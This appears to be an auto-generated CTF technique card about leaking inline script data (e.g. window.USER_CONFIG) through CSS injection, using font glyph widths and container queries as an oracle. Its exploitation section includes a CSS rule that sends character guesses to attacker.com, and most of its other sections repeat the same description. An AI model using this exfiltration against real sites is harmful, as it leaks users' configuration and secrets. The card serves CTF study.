# CTF Web - Advanced Client-Side Attacks - CSS Font Glyph Width + Container Query Exfiltration (UNbreakable 2026)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-792D58F64AB50CEE`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side-advanced.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#css-font-glyph-width-container-query-exfiltration-unbreakable-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(larpin): Exfiltrate inline script content (e.g., window.USER_CONFIG) via CSS injection without JavaScript execution. Uses custom font glyph widths and CSS container queries as an oracle.

## Concept

Apply the documented CSS Font Glyph Width + Container Query Exfiltration (UNbreakable 2026) technique when a challenge shows the same pattern.

## Objective

Apply the documented CSS Font Glyph Width + Container Query Exfiltration (UNbreakable 2026) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed.

## Indicators

- (larpin): Exfiltrate inline script content (e.g., window.USER_CONFIG) via CSS injection without JavaScript execution. Uses custom font glyph widths and CSS container queries as an
- CSS Font Glyph Width + Container Query Exfiltration (UNbreakable 2026)

## Phases

### analysis: Recognize CSS Font Glyph Width + Container Query Exfiltration (UNbreakable 2026)

(larpin): Exfiltrate inline script content (e.g., window.USER_CONFIG) via CSS injection without JavaScript execution. Uses custom font glyph widths and CSS container queries as an oracle.

### exploitation: CSS Font Glyph Width + Container Query Exfiltration (UNbreakable 2026)

Apply the documented css font glyph width + container query exfiltration (unbreakable 2026) technique with challenge-specific parameters and inspect the result.

Documented artifact:
@container (min-width: 150px) and (max-width: 160px) {
  .probe { background: url('https://attacker.com/?char=a&pos=0'); }
}

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side-advanced.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side-advanced.md#css-font-glyph-width-container-query-exfiltration-unbreakable-2026

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
